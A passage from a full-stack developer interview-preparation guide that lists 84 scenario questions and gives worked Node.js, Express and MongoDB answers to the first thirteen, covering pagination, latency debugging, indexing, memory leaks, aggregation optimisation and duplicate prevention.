# Full Stack Developer Interview Preparation Guide
## Scenario-Based Questions with Real-Time Examples

---

## 📋 Table of Contents (Click to Jump)

### 🚀 Scenario 1: API Performance
| # | Question | Link |
|---|----------|------|
| Q1 | API returns 1 lakh records. How will you optimize it? | [Jump →](#q1-api-returns-1-lakh-100000-records-how-will-you-optimize-it) |
| Q2 | API response takes 15 seconds. What will you check? | [Jump →](#q2-api-response-takes-15-seconds-what-will-you-check) |
| Q3 | Database query is slow. How will you debug it? | [Jump →](#q3-database-query-is-slow-how-will-you-debug-it) |
| Q4 | How will you identify whether the issue is in Node.js or Database? | [Jump →](#q4-how-will-you-identify-whether-the-issue-is-in-nodejs-or-database) |
| Q5 | API is consuming high CPU. What steps will you take? | [Jump →](#q5-api-is-consuming-high-cpu-what-steps-will-you-take) |
| Q6 | API memory usage keeps increasing. What could be the reason? | [Jump →](#q6-api-memory-usage-keeps-increasing-what-could-be-the-reason) |
| Q7 | API works fine locally but is slow in production. How will you investigate? | [Jump →](#q7-api-works-fine-locally-but-is-slow-in-production-how-will-you-investigate) |

### 🗄️ Scenario 2: MongoDB
| # | Question | Link |
|---|----------|------|
| Q8 | Collection has 5 crore records. Search is slow. What will you do? | [Jump →](#q8-collection-has-5-crore-50-million-records-search-is-slow-what-will-you-do) |
| Q9 | Aggregation pipeline is taking 20 seconds. How will you optimize it? | [Jump →](#q9-aggregation-pipeline-is-taking-20-seconds-how-will-you-optimize-it) |
| Q10 | Which fields would you index and why? | [Jump →](#q10-which-fields-would-you-index-and-why) |
| Q11 | How do you identify missing indexes? | [Jump →](#q11-how-do-you-identify-missing-indexes) |
| Q12 | What happens if you create indexes on every field? | [Jump →](#q12-what-happens-if-you-create-indexes-on-every-field) |
| Q13 | Duplicate records are getting inserted. How will you prevent this? | [Jump →](#q13-duplicate-records-are-getting-inserted-how-will-you-prevent-this) |
| Q14 | Multiple users update the same document. How will you handle it? | [Jump →](#q14-multiple-users-update-the-same-document-at-the-same-time-how-will-you-handle-it) |

### 🔐 Scenario 3: Authentication
| # | Question | Link |
|---|----------|------|
| Q15 | JWT token expires while user is working. What should happen? | [Jump →](#q15-jwt-token-expires-while-the-user-is-working-what-should-happen) |
| Q16 | A user logs out. How will you invalidate the JWT? | [Jump →](#q16-a-user-logs-out-how-will-you-invalidate-the-jwt) |
| Q17 | Someone steals a JWT token. How can you reduce the impact? | [Jump →](#q17-someone-steals-a-jwt-token-how-can-you-reduce-the-impact) |
| Q18 | Admin should access only admin APIs. How will you implement it? | [Jump →](#q18-admin-should-access-only-admin-apis-how-will-you-implement-it) |
| Q19 | Users making requests without authentication. How will you secure? | [Jump →](#q19-users-are-making-requests-without-authentication-how-will-you-secure-the-apis) |

### 🛡️ Scenario 4: Security
| # | Question | Link |
|---|----------|------|
| Q20 | API receiving 10,000 requests/min from one IP. What will you do? | [Jump →](#q20-your-api-is-receiving-10000-requests-per-minute-from-one-ip-what-will-you-do) |
| Q21 | Someone trying SQL/NoSQL Injection. How will you prevent? | [Jump →](#q21-someone-is-trying-sqlnosql-injection-how-will-you-prevent-it) |
| Q22 | How do you protect against XSS attacks? | [Jump →](#q22-how-do-you-protect-against-xss-attacks) |
| Q23 | API exposed publicly. What security measures before deployment? | [Jump →](#q23-api-is-exposed-publicly-what-security-measures-will-you-implement-before-deployment) |
| Q24 | Passwords stored in plain text. How to migrate to hashed? | [Jump →](#q24-passwords-are-stored-in-plain-text-in-an-old-project-how-would-you-migrate-to-hashed-passwords) |

### 📁 Scenario 5: File Upload
| # | Question | Link |
|---|----------|------|
| Q25 | Users upload 5 GB videos. How will you handle them? | [Jump →](#q25-users-upload-5-gb-videos-how-will-you-handle-them) |
| Q26 | Users upload 100 images simultaneously. What problems? | [Jump →](#q26-users-upload-100-images-simultaneously-what-problems-can-occur) |
| Q27 | How will you validate uploaded files? | [Jump →](#q27-how-will-you-validate-uploaded-files) |
| Q28 | Where will you store uploaded files in AWS? | [Jump →](#q28-where-will-you-store-uploaded-files-in-aws) |
| Q29 | How will you generate unique file names? | [Jump →](#q29-how-will-you-generate-unique-file-names) |

### ⚙️ Scenario 6: Express.js
| # | Question | Link |
|---|----------|------|
| Q30 | Middleware is not getting executed. How will you debug it? | [Jump →](#q30-middleware-is-not-getting-executed-how-will-you-debug-it) |
| Q31 | A request never reaches the controller. What could be wrong? | [Jump →](#q31-a-request-never-reaches-the-controller-what-could-be-wrong) |
| Q32 | API always returns 500 error. How will you debug it? | [Jump →](#q32-api-always-returns-500-internal-server-error-how-will-you-debug-it) |
| Q33 | How do you implement centralized error handling? | [Jump →](#q33-how-do-you-implement-centralized-error-handling) |

### 🟢 Scenario 7: Node.js
| # | Question | Link |
|---|----------|------|
| Q34 | Server CPU suddenly reaches 100%. How will you investigate? | [Jump →](#q34-server-cpu-suddenly-reaches-100-how-will-you-investigate) |
| Q35 | Node.js server crashes every few hours. What will you check? | [Jump →](#q35-nodejs-server-crashes-every-few-hours-what-will-you-check-first) |
| Q36 | Application has a memory leak. How will you identify it? | [Jump →](#q36-the-application-has-a-memory-leak-how-will-you-identify-it) |
| Q37 | Long-running calculation blocks all requests. How to solve? | [Jump →](#q37-a-long-running-calculation-blocks-all-requests-how-would-you-solve-this) |
| Q38 | Third-party API taking 30 seconds. How to protect your app? | [Jump →](#q38-a-third-party-api-is-taking-30-seconds-to-respond-how-will-you-protect-your-application) |

### 🐳 Scenario 8: Docker
| # | Question | Link |
|---|----------|------|
| Q39 | Docker container starts and exits immediately. Reasons? | [Jump →](#q39-docker-container-starts-and-exits-immediately-what-are-the-possible-reasons) |
| Q40 | Container works locally but not on server. How to debug? | [Jump →](#q40-container-works-locally-but-not-on-the-server-how-will-you-debug-it) |
| Q41 | Environment variables missing inside container. What to check? | [Jump →](#q41-environment-variables-are-missing-inside-the-container-what-will-you-check) |

### ☁️ Scenario 9: AWS
| # | Question | Link |
|---|----------|------|
| Q42 | EC2 running but app not accessible. What will you check? | [Jump →](#q42-ec2-instance-is-running-but-the-application-is-not-accessible-what-will-you-check) |
| Q43 | Users cannot upload to S3. Possible reasons? | [Jump →](#q43-users-cannot-upload-files-to-s3-what-are-the-possible-reasons) |
| Q44 | CloudWatch shows high CPU. How will you proceed? | [Jump →](#q44-cloudwatch-shows-high-cpu-usage-how-will-you-proceed) |
| Q45 | App unavailable after deployment. What steps? | [Jump →](#q45-application-becomes-unavailable-after-deployment-what-steps-will-you-take) |

### 🔗 Scenario 10: Microservices
| # | Question | Link |
|---|----------|------|
| Q46 | One microservice is down. How will others behave? | [Jump →](#q46-one-microservice-is-down-how-will-other-services-behave) |
| Q47 | Notification service slow. Sync or async? Why? | [Jump →](#q47-notification-service-is-slow-will-you-call-it-synchronously-or-asynchronously-why) |
| Q48 | How will two microservices communicate securely? | [Jump →](#q48-how-will-two-microservices-communicate-securely) |
| Q49 | How to trace request through multiple microservices? | [Jump →](#q49-how-will-you-trace-a-request-that-passes-through-multiple-microservices) |

### ⚡ Scenario 11: Caching
| # | Question | Link |
|---|----------|------|
| Q50 | Product API gets 50,000 req/min. How to reduce DB load? | [Jump →](#q50-product-api-receives-50000-requests-per-minute-how-will-you-reduce-database-load) |
| Q51 | Cached data outdated. How to refresh/invalidate? | [Jump →](#q51-cached-data-becomes-outdated-how-will-you-refresh-or-invalidate-the-cache) |
| Q52 | Redis goes down. How should the app behave? | [Jump →](#q52-redis-goes-down-how-should-the-application-behave) |

### 📊 Scenario 12: Logging & Monitoring
| # | Question | Link |
|---|----------|------|
| Q53 | Production issue can't be reproduced locally. How to investigate? | [Jump →](#q53-production-issue-is-reported-but-no-one-can-reproduce-it-locally-how-will-you-investigate) |
| Q54 | Intermittent failures. Which logs/metrics to check? | [Jump →](#q54-users-report-intermittent-failures-which-logs-and-metrics-will-you-check) |
| Q55 | How to correlate logs across multiple services? | [Jump →](#q55-how-would-you-correlate-logs-across-multiple-services) |

### 🚢 Scenario 13: Deployment & CI/CD
| # | Question | Link |
|---|----------|------|
| Q56 | Deployment failed. What is your rollback strategy? | [Jump →](#q56-deployment-failed-in-production-what-is-your-rollback-strategy) |
| Q57 | Tests pass locally but fail in CI. What could be the reasons? | [Jump →](#q57-tests-pass-locally-but-fail-in-the-ci-pipeline-what-could-be-the-reasons) |
| Q58 | How to ensure zero downtime during deployment? | [Jump →](#q58-how-do-you-ensure-zero-or-minimal-downtime-during-deployment) |

### 📐 Scenario 14: API Design
| # | Question | Link |
|---|----------|------|
| Q59 | Introducing breaking API change. How to avoid affecting clients? | [Jump →](#q59-you-need-to-introduce-a-breaking-api-change-how-will-you-avoid-affecting-existing-clients) |
| Q60 | Two teams consume your API. How to maintain backward compatibility? | [Jump →](#q60-two-different-teams-consume-your-api-how-will-you-maintain-backward-compatibility) |

### 💼 Scenario 15: Project-Based Questions
| # | Question | Link |
|---|----------|------|
| Q61 | Explain one API you built from end to end | [Jump →](#q61-explain-one-api-you-built-from-end-to-end) |
| Q62 | Which part of your project are you most proud of? | [Jump →](#q62-which-part-of-your-project-are-you-most-proud-of-and-why) |
| Q63 | Most challenging production bug you fixed | [Jump →](#q63-tell-us-about-the-most-challenging-production-bug-you-fixed) |
| Q64 | How did you optimize one slow API? | [Jump →](#q64-how-did-you-optimize-one-slow-api-in-your-project) |
| Q65 | Describe your application's architecture | [Jump →](#q65-describe-your-applications-architecture) |
| Q66-Q70 | Authentication, Deployment, Monitoring, Exceptions, Redesign | [Jump →](#q66-q70-quick-answers) |

### 🎁 Bonus: Additional Questions
| # | Question | Link |
|---|----------|------|
| Q71 | Event Loop in Node.js | [Jump →](#q71-what-is-the-event-loop-in-nodejs-explain-with-example) |
| Q72 | SQL vs NoSQL. When to use which? | [Jump →](#q72-difference-between-sql-and-nosql-when-to-use-which) |
| Q73 | Design Patterns in Node.js | [Jump →](#q73-what-are-design-patterns-youve-used-in-nodejs) |
| Q74 | Garbage Collection in Node.js | [Jump →](#q74-how-does-garbage-collection-work-in-nodejs) |
| Q75 | REST API best practices | [Jump →](#q75-explain-rest-api-best-practices) |
| Q76 | Monolithic vs Microservices | [Jump →](#q76-what-is-the-difference-between-monolithic-and-microservices-architecture) |
| Q77 | Database migrations in production | [Jump →](#q77-how-do-you-handle-database-migrations-in-production) |
| Q78 | WebSocket vs REST | [Jump →](#q78-explain-websocket-vs-rest-when-to-use-which) |
| Q79 | Environment-specific configurations | [Jump →](#q79-how-do-you-handle-environment-specific-configurations) |
| Q80 | Horizontal vs Vertical Scaling | [Jump →](#q80-what-is-horizontal-vs-vertical-scaling) |
| Q81 | Virtual DOM | [Jump →](#q81-what-is-virtual-dom-and-how-does-it-work) |
| Q82 | useEffect vs useLayoutEffect | [Jump →](#q82-useeffect-vs-uselayouteffect) |
| Q83 | React performance optimization | [Jump →](#q83-how-do-you-optimize-react-performance) |
| Q84 | State management (Context vs Redux vs Zustand) | [Jump →](#q84-what-is-state-management-when-to-use-context-vs-redux-vs-zustand) |

---

[⬆ Back to Top](#-table-of-contents-click-to-jump)

---

<a id="scenario-1-api-performance"></a>
## Scenario 1: API Performance

<a id="q1-api-returns-1-lakh-100000-records-how-will-you-optimize-it"></a>
### Q1. API returns 1 lakh (100,000) records. How will you optimize it?

> **📖 Definition:** Pagination means sending data in small chunks (pages) instead of the whole dataset in one response. Cursor-based pagination uses the last seen ID as a bookmark, so the DB does not skip rows.
>
> **🏢 Real-time Example:** An e-commerce app like Flipkart has lakhs of products. The product list page shows only 20-50 at a time and loads more as you scroll. If the API sent all 1 lakh products, the browser would hang and the server would run out of memory.

**Answer:**

Never return all records at once. Use these strategies:

1. **Pagination** (Most Important)
```javascript
// Cursor-based pagination (better for large datasets)
app.get('/api/products', async (req, res) => {
  const { lastId, limit = 50 } = req.query;
  
  const query = lastId ? { _id: { $gt: lastId } } : {};
  const products = await Product.find(query)
    .sort({ _id: 1 })
    .limit(parseInt(limit))
    .lean(); // .lean() returns plain JS objects, faster than Mongoose documents
  
  res.json({
    data: products,
    nextCursor: products.length ? products[products.length - 1]._id : null,
    hasMore: products.length === parseInt(limit)
  });
});
```

2. **Field Projection** – Return only needed fields
```javascript
const products = await Product.find({})
  .select('name price category') // Only these fields
  .lean();
```

3. **Compression** – Enable gzip
```javascript
const compression = require('compression');
app.use(compression()); // Reduces response size by 60-80%
```

4. **Caching** – Cache frequently accessed data
```javascript
const redis = require('redis');
const client = redis.createClient();

app.get('/api/products', async (req, res) => {
  const cached = await client.get('products:page:1');
  if (cached) return res.json(JSON.parse(cached));
  
  const products = await Product.find({}).limit(50).lean();
  await client.setEx('products:page:1', 3600, JSON.stringify(products));
  res.json(products);
});
```

5. **Streaming** – For very large exports
```javascript
app.get('/api/products/export', async (req, res) => {
  res.setHeader('Content-Type', 'application/json');
  res.write('[');
  
  const cursor = Product.find({}).cursor();
  let first = true;
  
  for await (const doc of cursor) {
    if (!first) res.write(',');
    res.write(JSON.stringify(doc));
    first = false;
  }
  
  res.write(']');
  res.end();
});
```

---

<a id="q2-api-response-takes-15-seconds-what-will-you-check"></a>
### Q2. API response takes 15 seconds. What will you check?

> **📖 Definition:** Latency debugging means finding which layer (network, Node.js code, database, third-party API) consumes the time in a slow request.
>
> **🏢 Real-time Example:** A food-delivery 'My Orders' page takes 15 seconds. Timing logs show the DB query takes 200ms, but a loop calls the restaurant API once per order (N+1 problem), taking 14 seconds. Fix: batch the calls.

**Answer:**

Systematic debugging approach:

1. **Add timing logs at each layer:**
```javascript
app.get('/api/orders', async (req, res) => {
  const start = Date.now();
  
  // Check DB query time
  const dbStart = Date.now();
  const orders = await Order.find({ userId: req.user.id }).lean();
  console.log(`DB Query: ${Date.now() - dbStart}ms`);
  
  // Check processing time
  const processStart = Date.now();
  const enrichedOrders = await enrichOrders(orders);
  console.log(`Processing: ${Date.now() - processStart}ms`);
  
  // Check third-party API time
  const apiStart = Date.now();
  const shipping = await getShippingStatus(orders);
  console.log(`External API: ${Date.now() - apiStart}ms`);
  
  console.log(`Total: ${Date.now() - start}ms`);
  res.json(enrichedOrders);
});
```

2. **Common causes:**
   - Missing database indexes
   - N+1 query problem (querying inside a loop)
   - Slow third-party API calls
   - Large payload serialization
   - Unoptimized aggregation pipelines
   - Network latency between app and DB

3. **Use APM tools:** New Relic, Datadog, or custom middleware
```javascript
// Simple performance monitoring middleware
app.use((req, res, next) => {
  const start = process.hrtime.bigint();
  res.on('finish', () => {
    const duration = Number(process.hrtime.bigint() - start) / 1e6;
    if (duration > 3000) {
      console.warn(`SLOW API: ${req.method} ${req.url} took ${duration}ms`);
    }
  });
  next();
});
```

---

<a id="q3-database-query-is-slow-how-will-you-debug-it"></a>
### Q3. Database query is slow. How will you debug it?

> **📖 Definition:** A slow query is one that scans too many documents. `explain()` shows the query plan: COLLSCAN (full scan, bad) or IXSCAN (index scan, good).
>
> **🏢 Real-time Example:** On a banking app, 'transactions in the last 7 days' is slow because there is no index on `createdAt`. After adding the index, the query drops from 8 seconds to 20ms.

**Answer:**

```javascript
// 1. Use .explain() to analyze query execution
const result = await Product.find({ category: 'electronics', price: { $gt: 100 } })
  .explain('executionStats');

console.log(result.executionStats);
// Look for:
// - totalDocsExamined vs totalKeysExamined (should be close)
// - executionTimeMillis
// - stage: "COLLSCAN" means NO index is being used (BAD!)
// - stage: "IXSCAN" means index is used (GOOD!)
```

```javascript
// 2. Enable MongoDB Profiler for slow queries
// In mongo shell:
db.setProfilingLevel(1, { slowms: 100 }); // Log queries > 100ms
db.system.profile.find().sort({ ts: -1 }).limit(5);
```

```javascript
// 3. Common fixes:
// Bad: Querying without index
db.orders.find({ status: "pending", createdAt: { $gte: lastWeek } });

// Fix: Create compound index
db.orders.createIndex({ status: 1, createdAt: -1 });

// Bad: Using $regex with leading wildcard
db.products.find({ name: { $regex: ".*phone.*" } }); // Full collection scan!

// Fix: Use text index
db.products.createIndex({ name: "text" });
db.products.find({ $text: { $search: "phone" } });
```

---

<a id="q4-how-will-you-identify-whether-the-issue-is-in-nodejs-or-database"></a>
### Q4. How will you identify whether the issue is in Node.js or Database?

> **📖 Definition:** Isolating the bottleneck means measuring time separately for the DB call, the JS processing, and the response serialization to see which one dominates.
>
> **🏢 Real-time Example:** A user list API is slow. Running the same query in the Mongo shell takes 50ms, but the API takes 3s. So the DB is fine; the Node.js code was running a heavy `.map()` with date calculations on 50,000 rows.

**Answer:**

```javascript
// Approach: Measure time at each boundary

const mongoose = require('mongoose');

// 1. Enable Mongoose debug mode
mongoose.set('debug', (collectionName, method, query, doc) => {
  console.log(`${collectionName}.${method}`, JSON.stringify(query));
});

// 2. Middleware to separate DB time from processing time
app.get('/api/users', async (req, res) => {
  const timings = {};
  
  // DB Time
  let start = Date.now();
  const users = await User.find({ active: true }).lean();
  timings.db = Date.now() - start;
  
  // Node.js processing time
  start = Date.now();
  const result = users.map(user => ({
    ...user,
    fullName: `${user.firstName} ${user.lastName}`,
    age: calculateAge(user.dob)
  }));
  timings.processing = Date.now() - start;
  
  // Serialization time
  start = Date.now();
  const json = JSON.stringify(result);
  timings.serialization = Date.now() - start;
  
  console.log('Timings:', timings);
  // Output: { db: 2500, processing: 50, serialization: 200 }
  // Conclusion: DB is the bottleneck
  
  res.json(result);
});
```

**Quick test:** Run the raw query in MongoDB shell. If it's fast there but slow in app, the issue is in Node.js (data transformation, memory, etc.).

---

<a id="q5-api-is-consuming-high-cpu-what-steps-will-you-take"></a>
### Q5. API is consuming high CPU. What steps will you take?

> **📖 Definition:** High CPU in Node.js usually means something is blocking the single-threaded event loop with synchronous, compute-heavy work.
>
> **🏢 Real-time Example:** A report API generates a PDF and calculates totals synchronously. When 20 people open it, CPU hits 100% and all other APIs freeze. Fix: move the work to a worker thread or a job queue.

**Answer:**

1. **Identify the bottleneck:**
```javascript
// Use clinic.js for profiling
// npm install -g clinic
// clinic doctor -- node server.js
// clinic flame -- node server.js  (generates flame graph)
```

2. **Common CPU-heavy operations:**
```javascript
// BAD: Synchronous JSON parsing of large files
const data = JSON.parse(fs.readFileSync('large-file.json'));

// GOOD: Stream parsing
const JSONStream = require('JSONStream');
const stream = fs.createReadStream('large-file.json')
  .pipe(JSONStream.parse('*'));

// BAD: Heavy computation on main thread
app.get('/api/report', (req, res) => {
  const result = generateComplexReport(data); // Blocks event loop!
  res.json(result);
});

// GOOD: Offload to worker thread
const { Worker } = require('worker_threads');

app.get('/api/report', (req, res) => {
  const worker = new Worker('./workers/report-generator.js', {
    workerData: { userId: req.user.id }
  });
  worker.on('message', (result) => res.json(result));
  worker.on('error', (err) => res.status(500).json({ error: err.message }));
});
```

3. **Check for infinite loops or recursive calls**
4. **Monitor with:** `process.cpuUsage()`, PM2, or `top` command

---

<a id="q6-api-memory-usage-keeps-increasing-what-could-be-the-reason"></a>
### Q6. API memory usage keeps increasing. What could be the reason?

> **📖 Definition:** A memory leak is memory that is no longer needed but is still referenced, so the garbage collector cannot free it. Memory grows until the process crashes (out of memory).
>
> **🏢 Real-time Example:** A server stores every request in a global array for 'logging'. After 3 days it holds millions of entries and the container is killed by Kubernetes with an OOMKilled status.

**Answer:**

Common causes of memory leaks:

```javascript
// 1. BAD: Global arrays that keep growing
const requestLog = []; // Never cleaned!
app.use((req, res, next) => {
  requestLog.push({ url: req.url, time: new Date() });
  next();
});

// FIX: Use bounded data structure or external logging
const requestLog = [];
app.use((req, res, next) => {
  requestLog.push({ url: req.url, time: new Date() });
  if (requestLog.length > 1000) requestLog.splice(0, 500); // Keep last 500
  next();
});

// 2. BAD: Event listeners not removed
function setupConnection(socket) {
  socket.on('data', handleData);
  // If setupConnection is called multiple times, listeners accumulate!
}

// FIX: Remove listeners on disconnect
function setupConnection(socket) {
  socket.on('data', handleData);
  socket.on('close', () => socket.removeAllListeners());
}

// 3. BAD: Closures holding references
function processLargeData() {
  const hugeArray = new Array(1000000).fill('data');
  return function() {
    // This closure keeps hugeArray in memory forever
    return hugeArray.length;
  };
}

// 4. Debugging memory leaks:
// Take heap snapshots
const v8 = require('v8');
setInterval(() => {
  const usage = process.memoryUsage();
  console.log(`Heap: ${Math.round(usage.heapUsed / 1024 / 1024)}MB`);
  if (usage.heapUsed > 500 * 1024 * 1024) {
    v8.writeHeapSnapshot(); // Creates .heapsnapshot file
  }
}, 30000);
```

---

<a id="q7-api-works-fine-locally-but-is-slow-in-production-how-will-you-investigate"></a>
### Q7. API works fine locally but is slow in production. How will you investigate?

> **📖 Definition:** Environment parity problem: local and production differ in data size, network, concurrency, resources and configuration.
>
> **🏢 Real-time Example:** A search API takes 50ms on your laptop with 100 rows. In production the table has 10 million rows and the index was never created there, so it takes 6 seconds.

**Answer:**

| Factor | Local | Production |
|--------|-------|------------|
| Data volume | 100 records | 10 million records |
| Network | localhost | Cross-region |
| Concurrency | 1 user | 1000+ users |
| Resources | 16GB RAM | 2GB container |

**Investigation steps:**

```javascript
// 1. Check connection pooling
// Local: 1 connection is fine
// Production: Need pool
mongoose.connect(MONGO_URI, {
  maxPoolSize: 50,      // Allow 50 concurrent connections
  minPoolSize: 10,
  socketTimeoutMS: 45000,
  serverSelectionTimeoutMS: 5000
});

// 2. Check if DNS resolution is slow
const dns = require('dns');
const start = Date.now();
dns.resolve('your-db-host.com', (err, addresses) => {
  console.log(`DNS resolution: ${Date.now() - start}ms`);
});

// 3. Check environment differences
console.log('Node version:', process.version);
console.log('Available memory:', process.memoryUsage());
console.log('CPU cores:', require('os').cpus().length);
console.log('ENV:', process.env.NODE_ENV);

// 4. Check if production has proper indexes
// Indexes might exist locally but not in production DB

// 5. Network latency between app server and DB
// Use: ping, traceroute, or measure connection time
```

---

<a id="scenario-2-mongodb"></a>
## Scenario 2: MongoDB

<a id="q8-collection-has-5-crore-50-million-records-search-is-slow-what-will-you-do"></a>
### Q8. Collection has 5 crore (50 million) records. Search is slow. What will you do?

> **📖 Definition:** Scaling search on very large collections relies on indexes, projections, archiving old data and sharding (splitting data across servers).
>
> **🏢 Real-time Example:** A telecom company stores 5 crore call records. Searching by phone number was slow. They added an index on `phoneNumber`, archived records older than 2 years, and sharded by region.

**Answer:**

```javascript
// 1. Proper Indexing (Most critical)
// If searching by email:
db.users.createIndex({ email: 1 });

// If searching by multiple fields:
db.users.createIndex({ city: 1, age: -1, createdAt: -1 });

// 2. Use covered queries (all fields from index, no document fetch)
db.users.find(
  { city: "Mumbai" },
  { _id: 0, city: 1, age: 1 } // Only indexed fields
).hint({ city: 1, age: -1 });

// 3. Partitioning / Sharding for 5 crore+ records
// Shard key selection is critical
sh.shardCollection("mydb.users", { city: "hashed" });

// 4. Use lean() and projection
const users = await User.find({ city: 'Delhi' })
  .select('name email phone')
  .lean()
  .limit(100);

// 5. Archive old data
// Move records older than 2 years to archive collection
const twoYearsAgo = new Date(Date.now() - 2 * 365 * 24 * 60 * 60 * 1000);
const oldRecords = await User.find({ lastLogin: { $lt: twoYearsAgo } });
await ArchivedUser.insertMany(oldRecords);
await User.deleteMany({ lastLogin: { $lt: twoYearsAgo } });

// 6. Text Search with Atlas Search (for full-text)
// Create Atlas Search index, then:
const results = await User.aggregate([
  { $search: { text: { query: "software engineer", path: "designation" } } },
  { $limit: 20 }
]);
```

---

<a id="q9-aggregation-pipeline-is-taking-20-seconds-how-will-you-optimize-it"></a>
### Q9. Aggregation pipeline is taking 20 seconds. How will you optimize it?

> **📖 Definition:** The aggregation pipeline is MongoDB's multi-stage data processing (`$match`, `$group`, `$lookup`...). Stage order matters because each stage feeds the next one.
>
> **🏢 Real-time Example:** A sales dashboard computes revenue per city. Putting `$match` (last month, delivered) before `$lookup` reduces 10 million orders to 200k before the join, so the query drops from 20s to 1s.

**Answer:**

```javascript
// BAD: Unoptimized pipeline
const result = await Order.aggregate([
  { $lookup: { from: 'users', localField: 'userId', foreignField: '_id', as: 'user' } },
  { $unwind: '$user' },
  { $match: { status: 'delivered', createdAt: { $gte: lastMonth } } }, // FILTER AFTER LOOKUP!
  { $group: { _id: '$user.city', totalRevenue: { $sum: '$amount' } } },
  { $sort: { totalRevenue: -1 } }
]);

// GOOD: Optimized pipeline
const result = await Order.aggregate([
  // 1. FILTER FIRST - reduce documents early
  { $match: { status: 'delivered', createdAt: { $gte: lastMonth } } },
  
  // 2. PROJECT only needed fields before lookup
  { $project: { userId: 1, amount: 1 } },
  
  // 3. LOOKUP after filtering
  { $lookup: { from: 'users', localField: 'userId', foreignField: '_id', as: 'user' } },
  { $unwind: '$user' },
  
  // 4. GROUP
  { $group: { _id: '$user.city', totalRevenue: { $sum: '$amount' } } },
  
  // 5. SORT and LIMIT
  { $sort: { totalRevenue: -1 } },
  { $limit: 10 }
]);

// Key Rules:
// - $match and $project as early as possible
// - Ensure $match uses indexed fields
// - Use allowDiskUse for large datasets
const result = await Order.aggregate(pipeline).option({ allowDiskUse: true });

// - Use $facet for multiple aggregations in one pass
const result = await Order.aggregate([
  { $match: { createdAt: { $gte: lastMonth } } },
  { $facet: {
    byStatus: [{ $group: { _id: '$status', count: { $sum: 1 } } }],
    byCity: [{ $group: { _id: '$city', revenue: { $sum: '$amount' } } }],
    total: [{ $count: 'count' }]
  }}
]);
```

---

<a id="q10-which-fields-would-you-index-and-why"></a>
### Q10. Which fields would you index and why?

> **📖 Definition:** An index is a sorted data structure (B-tree) that lets the DB find documents without scanning the whole collection. Index fields used in filters, sorts and joins.
>
> **🏢 Real-time Example:** Like a book's index page: to find 'Node.js' you do not read all 500 pages. In a login system, `email` is indexed (unique) so login lookups are instant.

**Answer:**

```javascript
// Rule: Index fields that appear in queries (filter, sort, join)

// 1. Fields used in WHERE/MATCH conditions
db.orders.createIndex({ status: 1 }); // Frequently filtered

// 2. Fields used in SORT
db.products.createIndex({ price: -1 }); // Sort by price descending

// 3. Compound indexes for combined queries
// Query: find orders by userId, sorted by date
db.orders.createIndex({ userId: 1, createdAt: -1 });

// 4. Unique fields
db.users.createIndex({ email: 1 }, { unique: true });

// 5. Fields used in JOIN ($lookup)
db.orders.createIndex({ userId: 1 }); // Foreign key equivalent

// 6. TTL index for auto-expiring documents
db.sessions.createIndex({ createdAt: 1 }, { expireAfterSeconds: 86400 });

// DON'T INDEX:
// - Fields with low cardinality (boolean, gender) unless compound
// - Fields rarely queried
// - Collections with heavy writes and few reads
```

---

<a id="q11-how-do-you-identify-missing-indexes"></a>
### Q11. How do you identify missing indexes?

> **📖 Definition:** Finding missing indexes means spotting queries that scan far more documents than they return.
>
> **🏢 Real-time Example:** In production, the profiler shows `GET /orders?status=pending` examining 2 million docs to return 40. That ratio shows a missing index on `status`.

**Answer:**

```javascript
// 1. MongoDB Profiler - finds slow queries
db.setProfilingLevel(1, { slowms: 100 });
db.system.profile.find({ millis: { $gt: 100 } }).sort({ ts: -1 });

// 2. explain() on suspected queries
const plan = await Order.find({ status: 'pending' }).explain('executionStats');
// If executionStats.totalDocsExamined >> executionStats.nReturned → missing index
// If winningPlan.stage === "COLLSCAN" → definitely missing index

// 3. MongoDB Atlas Performance Advisor (if using Atlas)
// Shows recommended indexes based on query patterns

// 4. Check existing indexes
db.orders.getIndexes();

// 5. Mongoose index warnings
mongoose.set('debug', true);
// In logs, look for queries scanning many documents

// 6. Use mongostat and mongotop
// mongostat shows operations per second
// mongotop shows time spent per collection
```

---

<a id="q12-what-happens-if-you-create-indexes-on-every-field"></a>
### Q12. What happens if you create indexes on every field?

> **📖 Definition:** Over-indexing means creating too many indexes. Each write must update every index, and indexes use RAM.
>
> **🏢 Real-time Example:** A logging collection with 12 indexes receives 5,000 inserts/sec. Inserts become slow and RAM fills with index data. Reducing to 2 useful indexes fixes it.

**Answer:**

**Problems:**
- **Slow writes:** Every INSERT/UPDATE/DELETE must update ALL indexes
- **High storage:** Indexes consume RAM and disk (can be larger than data itself)
- **Diminished returns:** MongoDB can only use ONE index per query (usually)
- **Memory pressure:** Indexes must fit in RAM for optimal performance

```javascript
// Example: Collection with 10 fields, all indexed
// Document insert time comparison:
// 0 indexes: ~1ms
// 3 indexes: ~3ms  
// 10 indexes: ~10ms+ per insert

// For a write-heavy collection (like analytics/logs):
// 1 million inserts/day × 10ms extra = 10,000 seconds wasted!

// Best Practice: Only index what you query
// Use compound indexes instead of multiple single-field indexes
// One compound index can serve multiple query patterns:
db.orders.createIndex({ userId: 1, status: 1, createdAt: -1 });
// Serves: find by userId, find by userId+status, find by userId+status+date
```

---

<a id="q13-duplicate-records-are-getting-inserted-how-will-you-prevent-this"></a>
### Q13. Duplicate records are getting inserted. How will you prevent this?

> **📖 Definition:** Uniqueness is enforced at the database level using a unique index, not only in application code, because concurrent requests can bypass app checks.
>
> **🏢 Real-time Example:** A user double-clicks 'Register' and two requests arrive together. Both pass the 'email exists?' check. A unique index on `email` makes the second insert fail with an E11000 error.

**Answer:**

```javascript
// 1. Unique Index (Best approach)
// Prevents duplicate emails
db.users.createIndex({ email: 1 }, { unique: true });

// Compound unique index (no duplicate order per user per product)
db.orders.createIndex({ userId: 1, productId: 1 }, { unique: true });

// In Mongoose schema:
const userSchema = new mongoose.Schema({
  email: { type: String, unique: true, required: true },
  phone: { type: String, unique: true, sparse: true } // sparse allows multiple nulls
});

// 2. Handle duplicate error gracefully
async function createUser(data) {
  try {
    const user = await User.create(data);
    return user;
  } catch (error) {
    if (error.code === 11000) { // MongoDB duplicate key error
      throw new Error('User with this email already exists');
    }
    throw error;
  }
}

// 3. Upsert pattern (update if exists, insert if not)
await Order.findOneAndUpdate(
  { userId: user.id, productId: product.id }, // filter
  { $set: { quantity: 1, updatedAt: new Date() } }, // update
  { upsert: true, new: true } // options
);

// 4. Idempotency key for API requests
app.post('/api/payments', async (req, res) => {
  const { idempotencyKey, amount, userId } = req.body;
  
  const existing = await Payment.findOne({ idempotencyKey });
  if (existing) return res.json(existing); // Return existing, don't create duplicate
  
  const payment = await Payment.create({ idempotencyKey, amount, userId });
